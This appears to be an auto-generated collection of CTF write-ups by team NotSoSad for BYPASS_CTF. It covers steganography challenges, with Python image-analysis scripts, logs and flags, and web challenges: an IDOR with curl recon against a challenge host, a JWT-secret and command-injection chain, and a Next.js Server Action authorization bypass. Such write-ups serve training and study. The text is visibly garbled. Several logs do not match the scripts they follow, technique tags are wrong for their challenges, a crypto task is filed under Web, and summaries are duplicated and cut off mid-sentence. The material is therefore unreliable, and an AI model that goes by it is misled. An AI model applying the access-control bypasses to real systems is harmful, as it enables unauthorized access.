    print(f"Channel {i}: min={ch.min()} max={ch.max()} mean={ch.mean():.4f} std={ch.std():.4f} bit0_mean={(ch&1).mean():.5f}")

if arr.shape[2] >= 3:
    r = arr[:, :, 0].astype(np.int16)
    g = arr[:, :, 1].astype(np.int16)
    b = arr[:, :, 2].astype(np.int16)
    for name, d in [("R-G", r-g), ("R-B", r-b), ("G-B", g-b)]:
        print(f"{name}: min={d.min()} max={d.max()} mean={d.mean():.4f} std={d.std():.4f} nonzero={(d!=0).sum()}")
        if (d != 0).sum() > 0:
            vals, cnts = np.unique(d.ravel(), return_counts=True)
            order = np.argsort(-cnts)[:15]
            print("  top vals:", [(int(vals[k]), int(cnts[k])) for k in order])
```

*Output (decrypt_flag.log):*
```text
��N e w   b e s t   v a l i d   e n e r g y :   1 2 5   ( r e s t a r t = 1 8 ) 
 
 
 
 = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = 
 
 S H A - 2 5 6   V E R I F I E D ! !   F L A G   D E C R Y P T E D : 
 
 B Y P A S S _ C T F { 0 n 3 _ p 3 b b l 3 _ 0 7 h 3 r _ w 4 y _ 7 0 _ v 1 c 7 0 r y } 
 
 = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = = 
 
 
```

### Step 2: Step-by-Step Technical Walkthrough
3.1 Workspace Triage, Stone Normalization & Hamming(15,11) Edges In D:\CTF\BypassCTF\brick_tax\, SOLVED_xor.png isolates the 240×240 tile region at pixel offset (56, 72) in 4 grayscale levels (0, 85, 170, 255 -> 0..3), while top_text.png (upscaled 6× nearest-neighbor) preserves...

*Script (`inspect2.py`):*
```python
import numpy as np
from PIL import Image

p = r"D:\CTF\BypassCTF\brick_tax\The_Brick_Tax (1).png"
arr = np.array(Image.open(p), dtype=np.int16)
H, W, _ = arr.shape
N = H // 6
print(f"Image: {W}x{H}, Grid: {N}x{N} cells of 6x6")

R, G, B = arr[:, :, 0], arr[:, :, 1], arr[:, :, 2]
RG = R - G
RB = R - B
GB = G - B

# Check if R-G, R-B, G-B are constant within each 6x6 block
for name, d in [("R-G", RG), ("R-B", RB), ("G-B", GB)]:
    blocks = d.reshape(N, 6, N, 6).transpose(0, 2, 1, 3)
    const = (blocks == blocks[:, :, 0:1, 0:1]).all(axis=(2, 3))
    print(f"{name}: constant in {const.sum()}/{N*N} 6x6 cells")

# Check if R, G, B themselves are constant within 6x6 blocks
for name, ch in [("R", R), ("G", G), ("B", B)]:
    blocks = ch.reshape(N, 6, N, 6).transpose(0, 2, 1, 3)
    const = (blocks == blocks[:, :, 0:1, 0:1]).all(axis=(2, 3))
    print(f"{name}: constant in {const.sum()}/{N*N} 6x6 cells")

# Extract 353x353 cell values
rg_c = RG[::6, ::6]
rb_c = RB[::6, ::6]
gb_c = GB[::6, ::6]

# Find the registration marks (outliers where R-G > 0 or G-B < 0)
ys, xs = np.where((rg_c > 0) | (gb_c < 0))
print(f"\nOutlier cells ({len(ys)}):")
for y, x in zip(ys, xs):
    print(f"  cell (row={y}, col={x}) px=({x*6},{y*6}): R-G={rg_c[y,x]}, R-B={rb_c[y,x]}, G-B={gb_c[y,x]}, RGB=({R[y*6,x*6]},{G[y*6,x*6]},{B[y*6,x*6]})")

# Print distributions of (G-R)//2 and (G-B)//2
print("\nUnique pairs of (R-G, G-B) and counts:")
pairs = np.stack([rg_c.ravel(), gb_c.ravel()], axis=1)
u, c = np.unique(pairs, axis=0, return_counts=True)
for (a, b), cnt in zip(u, c):
    print(f"  (R-G={a:+d}, G-B={b:+d}): {cnt}")

# Check symmetry/correlation of G-R and G-B
print("\nMin/max of R, G, B relative to (R+G+B)/3 or G:")
print("G - R unique:", np.unique(G - R))
print("G - B unique:", np.unique(G - B))
```

*Output (find_flag.log):*
```text
��T a r g e t   M I N _ C O S T   =   3 4 0 0 3 7 
 
     p e r m = ( 0 ,   1 ,   2 ,   3 ) :   l b 0 = 3 3 5 8 3 4   ( t a r g e t = 3 4 0 0 3 7 ) 
 
         d o n e   p e r m = ( 0 ,   1 ,   2 ,   3 ) :   n o d e s = 2 5 5 5   f o u n d = F a l s e 
 
     p e r m = ( 3 ,   2 ,   1 ,   0 ) :   l b 0 = 3 2 0 7 0 7   ( t a r g e t = 3 4 0 0 3 7 ) 
 
         d o n e   p e r m = ( 3 ,   2 ,   1 ,   0 ) :   n o d e s = 3 0 0 0 2 0   f o u n d = F a l s e 
 
     p e r m = ( 2 ,   3 ,   0 ,   1 ) :   l b 0 = 3 5 9 2 1 7   ( t a r g e t = 3 4 0 0 3 7 ) 
 
     p e r m = ( 0 ,   3 ,   2 ,   1 ) :   l b 0 = 3 3 3 7 6 5   ( t a r g e t = 3 4 0 0 3 7 ) 
 
         d o n e   p e r m = ( 0 ,   3 ,   2 ,   1 ) :   n o d e s = 7 7 8 8   f o u n d = F a l s e 
 
     p e r m = ( 1 ,   0 ,   3 ,   2 ) :   l b 0 = 3 2 4 0 5 3   ( t a r g e t = 3 4 0 0 3 7 ) 
 
         d o n e   p e r m = ( 1 ,   0 ,   3 ,   2 ) :   n o d e s = 1 3 8 4 6 3   f o u n d = F a l s e 
 
     p e r m = ( 3 ,   0 ,   1 ,   2 ) :   l b 0 = 3 2 6 6 2 7   ( t a r g e t = 3 4 0 0 3 7 ) 
 
         d o n e   p e r m = ( 3 ,   0 ,   1 ,   2 ) :   n o d e s = 3 0 0 0 1 9   f o u n d = F a l s e 
 
 
```

## Verified Flag
```text
BYPASS_CTF{0n3_p3bbl3_07h3r_w4y_70_v1c70ry}
```

## Takeaway
Systematic Steganography analysis and verification resolved The Brick Tax.

---

### The Colours We Lost

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** LSB / Stego, Heap / ROP Pwn, Geolocation / OSINT, SAT / Z3 Solver

## Challenge Description
> Inspecting D:\Downloads\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND and zero tEXt/zTXt/iTXt metadata chunks—pointing directly to spatial bit-plane steganography. 3.

File: Artifact required

## Triage & Core Vulnerability Summary
Inspecting D:\Downloads\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND and zero tEXt/zTXt/iTXt metadata chunks—pointing directly to spatial bit-plane steganography. 3. Channel & Bit-Plane Extraction (RGB Order) Extracting bit plane 0 (val & 1) independently for each color channel across the target region (y = 410..660, x = 110..920) cleanly isolates one uppercase word per channel in standard R -> G -> B order: 4.

Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): Lossless PNG Triage, RGB Bit-Plane 0 Extraction & what3words Geocoding. Figure 5.2 — User-Provided Verification Screenshot showing the 

**Core Mechanism:** Inspecting D:\Downloads\The_Colours_We_Lost.png in read-only mode confirms an intact 1,296,425-byte 1920×1080 8-bit RGB PNG with zero trailing bytes after IEND and zero tEXt/zTXt/iTXt metadata chunks—pointing directly to spatial bit-plane steganography. 3.

## Chronological Investigation & Execution
### Step 1: The Colours We Lost
Approach-First Steganography & OSINT Analysis: Lossless Artifact Triage, RGB Bit-Plane 0 Extraction, what3words Geocoding & Coordinate Rounding

### Step 2: Executive Summary
The Colours We Lost combines classic RGB least-significant-bit (LSB) spatial steganography with what3words OSINT geocoding. A critical first-principles triage step catches a common operational pitfall: chat-attached JPEG copies undergo lossy re-encoding (4:2:0 chroma...

### Step 3: Lessons Learned
Lossless Artifact Discipline: Lossless disk inspection is mandatory for spatial LSB steganography; never analyze chat-compressed or platform-reencoded JPEG derivatives.

## Verified Flag
```text
BYPASS_CTF{18.607,73.875}
```

## Takeaway
Systematic Steganography analysis and verification resolved The Colours We Lost.

---

### The Drawer Ledger

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Reed-Solomon / ECC, LSB / Stego, SAT / Z3 Solver

## Challenge Description
> Direct inspection of D:\CTF\BypassCTF\drawer\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero post-IEND data. Palette analysis reveals the exact 64×4 alias structure:

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/the-drawer-ledger)

## Triage & Core Vulnerability Summary
Direct inspection of D:\CTF\BypassCTF\drawer\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero post-IEND data. Palette analysis reveals the exact 64×4 alias structure:

**Core Mechanism:** Direct inspection of D:\CTF\BypassCTF\drawer\The_Drawer_Ledger (1).png confirms an unmodified PNG container with standard chunk ordering and zero post-IEND data. Palette analysis reveals the exact 64×4 alias structure:

## Chronological Investigation & Execution
### Step 1: The Drawer Ledger
Palette-Alias Steganography, Permutation Recovery, DRWR SAT Solving & RM(4,10) Reed-Muller Majority-Logic Decoding

### Step 2: Executive Summary & Threat/Puzzle Model
The Drawer Ledger conceals a multi-layer cryptographic archive inside an apparently normal 2304×2304 paletted PNG (color_type = 3, bit_depth = 8) with zero trailing bytes after IEND.

### Step 3: Step-by-Step Technical Walkthrough
4.1 Palette Aliasing & 8×8-Cell Grid (288×288) Readout Because each of the 64 RGB colors appears 4 times in PLTE, every pixel's palette index maps deterministically to one of 4 global ink classes (0..3) of 64 indices each without altering the rendered RGB image.

## Verified Flag
```text
BYPASS_CTF{l457_5p00n_54v3d_c1v1l1z4710n}
```

## Takeaway
Palette Deduplication: Canonicalize indexed PNG palettes by deduplicating identical RGB entries and remapping pixel indices before distribution. Canonical Re-encoding: Re-encode untrusted PNGs into fresh RGB/RGBA buffers to eliminate palette-index side channels.

---

### The Ladder Tax

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Heap / ROP Pwn

## Challenge Description
> Two exhausted survivors documented the least glamorous part of crossing a ruined city. A Firefly survey team kept the same image as a stack of faulty exposures, with a final route somewhere in the recording. fyi, these images are ai generated, we ran out of memes xD

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Steganography/Ladder%20Tax)

## Triage & Core Vulnerability Summary
`The Ladder Tax` is a multi-stage steganography, tomography, combinatorial optimization, and lattice-cryptanalysis challenge packaged inside a single 129-frame Animated PNG (APNG): 1. **Hadamard Exposure Unmixing (Frames 1–8):** Recover 8 binary planes hidden across 8 unordered `R = -B` exposure frames, revealing a plain-text specification banner and two SHA-256-verified JSON shards (`LDR0` and `LDR1`). 2.

- **Initial chat upload failure (significant diagnostic finding):** Inspecting `media_1798366135131_287f30ea.jpg` showed standard IJG quality-85 quantization tables (`scale = 30`), only markers `SOI → DQT → SOF0 → DHT → SOS → EOI` with `0` trailing bytes, no magic signatures, and normal JPEG ringing in contrast-stretched/YCbCr/FFT views. Switching to the unmodified original file (`The_Ladder_Tax.png`) revealed the APNG container.

**Core Mechanism:** 1. **Orthogonal Hadamard Exposures (Frames 1–8):** Differencing each frame `1..8` against Frame 0 crop `[300:476, 64:640]` showed exact `2×2`-uniform blocks with `G = 0`, `R = -B`, and `R ∈ {-8, -6, -4, -2, 0, 2, 4, 6, 8}` (so `R // 2 ∈ [-4, 4]`). All 8 frames had identical `R // 2` parity (`mod 2`). Testing all `128` sign vectors `w ∈ {±1}^8` (`w[0] = 1`) yielded exactly **8** orthogonal Hadamard vectors where `(stack * w).sum(axis=0)` collapsed to the binary set `{-4, 4}`.

## Chronological Investigation & Execution
### Step 1: Locate the intact APNG and parse chunk metadata
Copied `The_Ladder_Tax.png` into the workspace and parsed the PNG/APNG chunk sequence (`IHDR`, `acTL`, `fcTL`, `IDAT`, `fdAT`, `IEND`). Key output: Delay frequency check for frames `9–128`: `40` unique labels in `1..44`, each appearing exactly `3` times, missing `[17, 21, 32, 37]`.

*Script (`inspect_apng.py`):*
```python
import struct
import hashlib
from pathlib import Path
from collections import Counter

b = Path("The_Ladder_Tax.png").read_bytes()
assert b[:8] == b"\x89PNG\r\n\x1a\n"

print("=== APNG CONTAINER ===")
print("Size:", len(b), "bytes")
print("SHA256:", hashlib.sha256(b).hexdigest())

p = 8
frames = []
chunks = 0

while p + 12 <= len(b):
    n, tag = struct.unpack_from(">I4s", b, p)
    raw = b[p+8:p+8+n]
    chunks += 1

    if tag == b"IHDR":
        w,h,bd,ct = struct.unpack_from(">IIBB", raw)
        print(f"Dimensions: {w}x{h}, depth={bd}, color type={ct}")

    elif tag == b"acTL":
        count, plays = struct.unpack(">II", raw)
        print("Declared frames:", count)

    elif tag == b"fcTL":
        frames.append(struct.unpack(">IIIIIHHBB", raw))

    p += n + 12
    if tag == b"IEND":
        break

print("PNG chunks:", chunks)
print("Actual frames:", len(frames))
print("Trailing bytes:", len(b)-p)

print("\n=== FRAME GROUPS ===")
print("Baseline frames:", len(frames[:1]))
print("Exposure frames:", len(frames[1:9]))
print("Projection frames:", len(frames[9:]))

labels = Counter(f[5] for f in frames[9:])
print("Unique projection labels:", len(labels))
print("Copies per label:", sorted(set(labels.values())))
print("Missing labels:", sorted(set(range(1,45))-labels.keys()))
```

*Output (Step Output):*
```text
IHDR: 960x960 bd=8 ct=2
   acTL: num_frames=129 num_plays=0
     frame   0: seq=  0 960x960 @(0,0) delay=100/100 dop=0 bop=0
     frame   1: seq=  1 576x176 @(64,300) delay=202/100 dop=0 bop=0
     ...
     frame   8: seq= 15 576x176 @(64,300) delay=203/100 dop=0 bop=0
     frame   9: seq= 17 72x264 @(64,128) delay=8/100 dop=0 bop=0
     ...
     frame 128: seq=255 72x264 @(64,128) delay=23/100 dop=0 bop=0
```

- Screenshot: Apng Container Inspection (`./evidence/the-ladder-tax/01-apng-container-inspection.png`)

### Step 2: Extract the 8 Hadamard planes and recover `spec.json`
Computed `diff = (frame - base)[::2, ::2, 0] // 2` for frames `1–8` sorted by delay `201..208`, checked all 128 sign vectors `w ∈ {±1}^8` (`w[0] = 1`), and extracted the 8 binary planes (`{-4, 4}`). - Plane 7 (`[1, 1, 1, 1, 1, -1, -1, -1]`) yielded the readable instruction image (`f18_combo1.png`).

*Output (Step Output):*
```text
FOUND LDR1 comb=(0, 3, 5, 6) inv=0 len=2141 sha256_ok=True
   FOUND LDR0 comb=(1, 2, 3, 4) inv=0 len=2141 sha256_ok=True
   Joined length: 4282
```

- Screenshot: Hadamard Exposure Recovery (`./evidence/the-ladder-tax/02-hadamard-exposure-recovery.png`)

### Step 3: Decode the filter log anchors and 120 rung projection frames
Decompressed `IDAT`/`fdAT` scanlines to extract the filter type byte of every scanline across Frame 0 and exposures `201..208`, decoded base-5 integers, and parsed the 120 `72×264` frames (`6×6` modules, polarity `R - B > 0`):

*Output (Step Output):*
```text
Filter log length: 2368 Anchor count: 250
   Parsed 250 anchors! First 5: [(10, 21, 43), (39, 18, 43), (20, 26, 62), (34, 32, 15), (14, 18, 52)]
   frame 9 diff R/G/B uniq: [-3, 3] [0] [-3, 3]
   frame 9 6x6 block std max: 0.0
   Anchor labels check (polarity d>0):
     lbl= 1: bad=0, total=58551
     lbl= 2: bad=0, total=58551
     lbl= 3: bad=0, total=58551
     lbl= 4: bad=0, total=58551
     lbl= 5: bad=0, total=58551
     lbl= 6: bad=0, total=58551
     lbl= 7: bad=0, total=58551
     lbl=44: bad=0, total=58551
```

- Screenshot: Tomographic Reconstruction (`./evidence/the-ladder-tax/03-tomographic-reconstruction.png`)

### Step 4: Repair projections, match shuffled slopes, and reconstruct `M`
Repaired all 32 unanchored labels uniquely using exact total `58551`, saved `data.npz`, and ran Hungarian assignment + 2-opt swaps against the anchor residual: Solved the `250 × 168` linear least-squares system for the 4 missing slopes `[9, 17, 25, 36]` and reconstructed `M`: Saved the exact matrix to `grid.txt`.

*Output (Step Output):*
```text
Uniquely repaired: 40/40, ambiguous: 0
   Initial std(av-mu): 17.63474252718196 After subtracting 8 known slopes: 16.080920176335844 expected: 15.951224791959906
   After subtracting Hungarian 32 slopes, residual std: 9.96867529248867 expected for TRUE match: 5.317074930653302
   Initial err=24844.82
   Iter 0: err=13859.87, std=7.413, missing=[9, 20, 25, 36]
   Iter 1: err=8867.81, std=5.955, missing=[9, 17, 25, 42]
   Iter 2: err=6633.52, std=5.150, missing=[9, 17, 25, 36]
   Iter 3: err=6633.52, std=5.150, missing=[9, 17, 25, 36]
```

- Screenshot: Optimal Route Verification (`./evidence/the-ladder-tax/04-optimal-route-verification.png`)

### Step 5: Solve the constrained shortest-path DP and decrypt the outer envelope
Compiled and executed `solve_dp.cpp` (`g++ -O3`): Recovered optimal route (`path.json`, length `65`): Independently verified all constraints and decrypted `spec['sealed']` using `key = SHA256(compact_path_json)` and HMAC-SHA256 CTR stream: The decrypted JSON (`inner.json`) specified the HNP register over `p = 2^61 - 1` with 36 quantized...

*Output (Step Output):*
```text
BEST primary=237 secondary=31603 best_d=1
     d=0: 1022202248735 (238, 32287)
     d=1: 1017907280755 (237, 31603)
```

- Screenshot: Final Flag Verification (`./evidence/the-ladder-tax/05-final-flag-verification.png`)

### Step 6: Recover `z` via LLL lattice reduction and decrypt the flag
Executed `solve_hnp.py` using a 27-dimensional Kannan embedding lattice (`m = 20`, `S_u = 2^25`, `K = 2^61`). Output from `task-105.log`:

*Output (Step Output):*
```text
Trial 1: FOUND z=[35900510938410147, 1710646391533624967, 737954183725865737, 1497640478797869895, 938270050401056517, 2177549792023700243], good=34/36!
   Outlier indices (1-based): [20, 27]
   SHA256 match: True (ffed46d5df098cd3c67a12f312b05e5304870d9b7c8ff1210a6bc3e18e412444)
   FLAG: BYPASS_CTF{gr4v17y_h45_n0_jur15d1c710n}
```

## Verified Flag
```text
BYPASS_CTF{gr4v17y_h45_n0_jur15d1c710n}
```

## Takeaway
Deterministic verification across all Steganography stages recovered The Ladder Tax.

---

### The Last Exposure

- **Team:** NotSoSad
- **Category:** Steganography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, LSB / Stego, Heap / ROP Pwn

## Challenge Description
> Inspecting D:\CTF\Downloads\The_Last_Exposure.zip locally confirms a single uncompressed/stored-frame AVI container (footage.avi, 124,440,296 bytes).

File: Artifact required

## Triage & Core Vulnerability Summary
Inspecting D:\CTF\Downloads\The_Last_Exposure.zip locally confirms a single uncompressed/stored-frame AVI container (footage.avi, 124,440,296 bytes). Parsing the RIFF AVI main header (avih) confirms 960 frames at 480×270 resolution (8-bit paletted grayscale pal8, ~129,600 bytes/frame × 960 ≈ 124.4 MB).

**Core Mechanism:** Inspecting D:\CTF\Downloads\The_Last_Exposure.zip locally confirms a single uncompressed/stored-frame AVI container (footage.avi, 124,440,296 bytes). Parsing the RIFF AVI main header (avih) confirms 960 frames at 480×270 resolution (8-bit paletted grayscale pal8, ~129,600 bytes/frame × 960 ≈ 124.4 MB).

## Chronological Investigation & Execution
### Step 1: The Last Exposure
AVI Frame Forensics: DVR Recovery Headers, CAP-ID Exposure Grouping, ±4 Intensity Bitmap Extraction & SHA-256 Chain Traversal

### Step 2: Executive Summary & Threat/Puzzle Model
The Last Exposure presents a 960-frame uncompressed grayscale DVR capture (footage.avi, 480×270 pal8). While casual playback shows routine surveillance footage with a camera HUD timestamp/capture ID, an audit trailer and recovery headers embedded in the opening and closing...

### Step 3: Step-by-Step Technical Walkthrough
4.1 DVR Recovery Headers (Frames 0–71) & Audit Trailer (Frames 912–959) Frames 0–71 contain the DVR recovery specification, and frames 912–959 contain the closing audit trailer.

## Verified Flag
```text
BYPASS_CTF{th3_c4m3r4_n3v3r_bl1nk3d}
```

## Takeaway
Lossless Frame Sanitization: Re-encode raw/uncompressed surveillance exports with lossy quantization or frame-level normalization when covert-channel sanitization is required. Differential Frame Auditing: Flag near-duplicate frames with identical HUD metadata (CAP-IDs) that exhibit low-amplitude (±4) spatial text differentials.

---

## Web

### Build Games

- **Team:** NotSoSad
- **Category:** Web
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, SQLi / Web

## Challenge Description
> 🎮 Build Games is our brand-new browser arcade — sign in, climb the leaderboard, and play. Demo account: priya / priya123

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Web/Build%20Games)

## Triage & Core Vulnerability Summary
Build Games was an authenticated browser arcade with a player leaderboard, score submission and individual profile cards. The objective was to recover the flag from the private staff account. The vulnerability was Insecure Direct Object Reference (IDOR), a form of broken object-level access control in the player-profile route.

The initial request to the homepage returned HTML containing a sign-in form with method `POST` and action `/login`, fields named `username` and `password`, and a registration link at `/register`. The `/robots.txt` request returned `404 Not Found`. The responses were consistent with an Express-style application, although the server framework and source code were not independently verified. After authentication, the dashboard showed user `priya` and exposed a link to `/player/8`.

**Core Mechanism:** The profile route used a numeric player ID supplied directly in the URL. Hiding the staff player's hyperlink in the leaderboard did not prevent a client from requesting its profile directly. An authenticated demo session could retrieve the staff player object and its private vault by changing the requested object ID. The observed response demonstrates ineffective server-side object authorization on this route; the exact backend implementation is unknown.

## Chronological Investigation & Execution
### Step 1: 1. Build Games
**Points:** 100 **Author:** devjr

- Screenshot: Evidence Inventory (`./evidence/build-games/01-evidence-inventory.png`)

### Step 2: Challenge Overview
Build Games was an authenticated browser arcade with a player leaderboard, score submission and individual profile cards. The objective was to recover the flag from the private staff account.

- Screenshot: Initial Recon Login Form (`./evidence/build-games/02-initial-recon-login-form.png`)

### Step 3: Initial Observations
The initial request to the homepage returned HTML containing a sign-in form with method `POST` and action `/login`, fields named `username` and `password`, and a registration link at `/register`. The `/robots.txt` request returned `404 Not Found`.

- Screenshot: Demo Login Redirect (`./evidence/build-games/03-demo-login-redirect.png`)

### Step 4: Technical Analysis
The profile route used a numeric player ID supplied directly in the URL. Hiding the staff player's hyperlink in the leaderboard did not prevent a client from requesting its profile directly.

- Screenshot: Leaderboard Staff Clue (`./evidence/build-games/04-leaderboard-staff-clue.png`)

### Step 5: Solution Walkthrough
**1. Inspect the public application** The following initial requests were actually recorded: ~~~bash BASE="http://20.207.193.56:8081" curl -i "BASE/" curl -i "BASE/robots.txt" ~~~ Relevant response excerpts (omitting styling and unrelated markup): ~~~http...

- Screenshot: Idor Player1 Final Flag (`./evidence/build-games/05-idor-player1-final-flag.png`)

### Step 6: Solution Script / Proof of Concept
The actual login and direct-profile `curl` commands are included in Steps 2 and 4. No standalone script was used; a separate replacement exploit is unnecessary.

## Verified Flag
```text
BYPASS_CTF{1d0r_pl4y3r_l0ck3r_1d_sw4p}
```

## Takeaway
Deterministic verification across all Web stages recovered Build Games.

---

### InternalOps

- **Team:** NotSoSad
- **Category:** Web
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** Web

## Challenge Description
> 

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Web/InternalOps)

## Triage & Core Vulnerability Summary


**Core Mechanism:** The reported solution identified two related trust-boundary failures in the application: an insecure authentication configuration and unsafe processing of repository settings.

## Chronological Investigation & Execution
### Step 1: Approach
The reported solution identified two related trust-boundary failures in the application: an insecure authentication configuration and unsafe processing of repository settings.

- Screenshot: Challenge Evidence (`./evidence/internalops/01-challenge-evidence.png`)

### Step 2: 1. Authentication weakness
The application reportedly used a predictable fallback JWT signing secret when a deployment-specific secret was not configured. This undermined the authenticity of the token claims.

- Screenshot: Authentication Evidence (`./evidence/internalops/02-authentication-evidence.png`)

### Step 3: 2. Unsafe repository processing
The repository management feature reportedly incorporated configuration fields into shell-based Git operations without a safe argument boundary.

- Screenshot: Flag Recovery (`./evidence/internalops/03-flag-recovery.png`)

### Step 4: 3. Result
The supplied solution records that command results were visible in the application's repository output and that the challenge flag was recovered. **Flag:** `BYPASS{315ab86e7c2e336503739613bb7adda1}`

### Step 5: Security lessons
- Require a strong, unique signing secret and reject missing or insecure production configuration. - Validate administrative authorization using server-side identity and permission checks.

### Step 6: Conclusion
The challenge illustrates that a failure in authentication can amplify a second failure in downstream command handling. Both boundaries need independent safeguards so that compromising one does not automatically compromise the other.

## Verified Flag
```text
BYPASS{315ab86e7c2e336503739613bb7adda1}
```

## Takeaway
The challenge illustrates that a failure in authentication can amplify a second failure in downstream command handling. Both boundaries need independent safeguards so that compromising one does not automatically compromise the other.

---

### Need To Know

- **Team:** NotSoSad
- **Category:** Web
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** ELF / Binary RE, SQLi / Web

## Challenge Description
> Browsing NorthfallOps as a standard authenticated user grants access to /dashboard, where no admin controls are visible in the DOM. Inspecting loaded Next.js static chunks identifies the dashboard bundle: Evidence Retention Note: The live NorthfallOps web...

File: Artifact required

## Triage & Core Vulnerability Summary
Browsing NorthfallOps as a standard authenticated user grants access to /dashboard, where no admin controls are visible in the DOM. Inspecting loaded Next.js static chunks identifies the dashboard bundle:

Evidence Retention Note: The live NorthfallOps web instance is offline and browser DevTools captures were not retained on disk, so live UI/network screenshots are intentionally omitted rather than fabricated. Figure 6.1 — Reconstructed Pipeline (Not a Live Capture)

**Core Mechanism:** Browsing NorthfallOps as a standard authenticated user grants access to /dashboard, where no admin controls are visible in the DOM. Inspecting loaded Next.js static chunks identifies the dashboard bundle: Evidence Retention Note: The live NorthfallOps web instance is offline and browser DevTools captures were not retained on disk, so live UI/network screenshots are intentionally omitted rather than fabricated. Figure 6.1 — Reconstructed Pipeline (Not a Live Capture)

## Chronological Investigation & Execution
### Step 1: Need To Know
Next.js Server Action Authorization Bypass: Client-Side Chunk Enumeration & Unprotected rotateMasterKey Invocation

### Step 2: Executive Summary & Threat/Puzzle Model
Need To Know targets a Next.js App Router web application (NorthfallOps) where administrative functionality is enforced only in the client-side UI.

### Step 3: Step-by-Step Technical Walkthrough
4.1 Client-Side Role Gating vs. Exposed Server Action ID In Next.js App Router, Server Actions are invoked by sending a POST request to the route with a Next-Action HTTP header carrying the 40-hex-character action hash.

## Verified Flag
```text
bypass{f1c7d2bb1aa2a930fc7bf031}
```

## Takeaway
Enforce Server-Side AuthZ: Every Next.js Server Action is a public HTTP POST endpoint; always validate the authenticated session and user role inside the Server Action function itself before executing privileged logic. Zero Trust in Client Gating: Never rely on UI conditional rendering (role === 'admin') or unguessable action hashes as an access control boundary.

---

### Paper Trail (Vantage Markets)

- **Team:** NotSoSad
- **Category:** Web
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** SQLi / Web

## Challenge Description
> Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

File: Artifact required

## Triage & Core Vulnerability Summary
Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

**Core Mechanism:** Figure 6.1 — Reconstructed Pipeline (Not a Live Capture): GF(2) Linearity Breakdown, KPA Key Cancellation & Gauss-Jordan Key Recovery. Figure 6.2 — User-Provided Verification Screenshot showing the confirmed flag.

## Chronological Investigation & Execution
### Step 1: VANTAGE
Approach-First Algebraic Cryptanalysis: GF(2)-Linear S-Box Reduction, Known-Plaintext CTR Key Cancellation & Full 128-Bit Key Recovery via Gauss-Jordan Elimination

### Step 2: Executive Summary
VANTAGE implements a custom 128-bit, 10-round SPN block cipher in CTR mode (cipher.py) and provides a captured nonce plus a 76-byte (4.75-block) ciphertext in output.txt.

### Step 3: Known-Plaintext Keystream & Key Recovery Workflow
4.1 Step 1 — Keystream Recovery via Known Header (0 Key Queries) The first 16 bytes of plaintext are known to be P0 = b'vantage-markets:'. XORing P0 with the first 16-byte ciphertext block C0 directly yields the block-0 keystream KS0 = C0 ^ P0 = E_K(X0), where X0 = (nonce || 0).

### Step 4: Remediation Notes
Enforce Nonlinear Confusion: Replace GF(2)-linear byte transforms (_rotl8(gmul(x, c), k)) with a genuinely nonlinear S-box (such as finite-field inversion x^(-1) in GF(2^8) followed by an affine transform, as in AES) so rounds cannot collapse into A*X ^ B*K ^ C.

## Verified Flag
```text
bypass{f5b39799929fb13f268d5c13}
```

## Takeaway
Systematic Web analysis and verification resolved Paper Trail (Vantage Markets).

---
